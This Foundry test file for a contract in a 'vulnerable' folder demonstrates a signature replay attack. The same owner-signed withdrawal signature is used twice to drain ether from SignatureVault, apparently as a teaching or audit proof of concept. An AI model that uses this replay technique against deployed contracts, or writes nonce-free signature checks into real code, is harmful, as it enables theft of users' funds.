// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "@openzeppelin/contracts/utils/cryptography/MessageHashUtils.sol";
import {SignatureVault} from "../src/vulnerable/SignatureVault.sol";

contract SignatureVaultTest is Test {
    SignatureVault vault;

    uint256 ownerPrivateKey = 0xA11CE;
    address ownerAddr;
    address bob = address(0x8);

    function setUp() public {
        ownerAddr = vm.addr(ownerPrivateKey);

        vm.prank(ownerAddr);
        vault = new SignatureVault();

        vm.deal(ownerAddr, 10 ether);
        vm.prank(ownerAddr);
        vault.deposit{value: 10 ether}();
    }

    function testReplayAttack() public {
        uint256 amount = 1 ether;

        bytes32 messageHash = keccak256(abi.encodePacked(bob, amount));
        bytes32 ethSignedMessageHash = MessageHashUtils.toEthSignedMessageHash(messageHash);

        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ownerPrivateKey, ethSignedMessageHash);
        bytes memory signature = abi.encodePacked(r, s, v);

        console.log("Vault balance before:", address(vault).balance);
        console.log("Bob balance before:", bob.balance);

        vm.prank(bob);
        vault.withdraw(bob, amount, signature);

        console.log("Vault balance after 1st withdraw:", address(vault).balance);
        console.log("Bob balance after 1st withdraw:", bob.balance);

        // replay the exact same signature again
        vm.prank(bob);
        vault.withdraw(bob, amount, signature);

        console.log("Vault balance after 2nd withdraw:", address(vault).balance);
        console.log("Bob balance after 2nd withdraw:", bob.balance);
    }
}
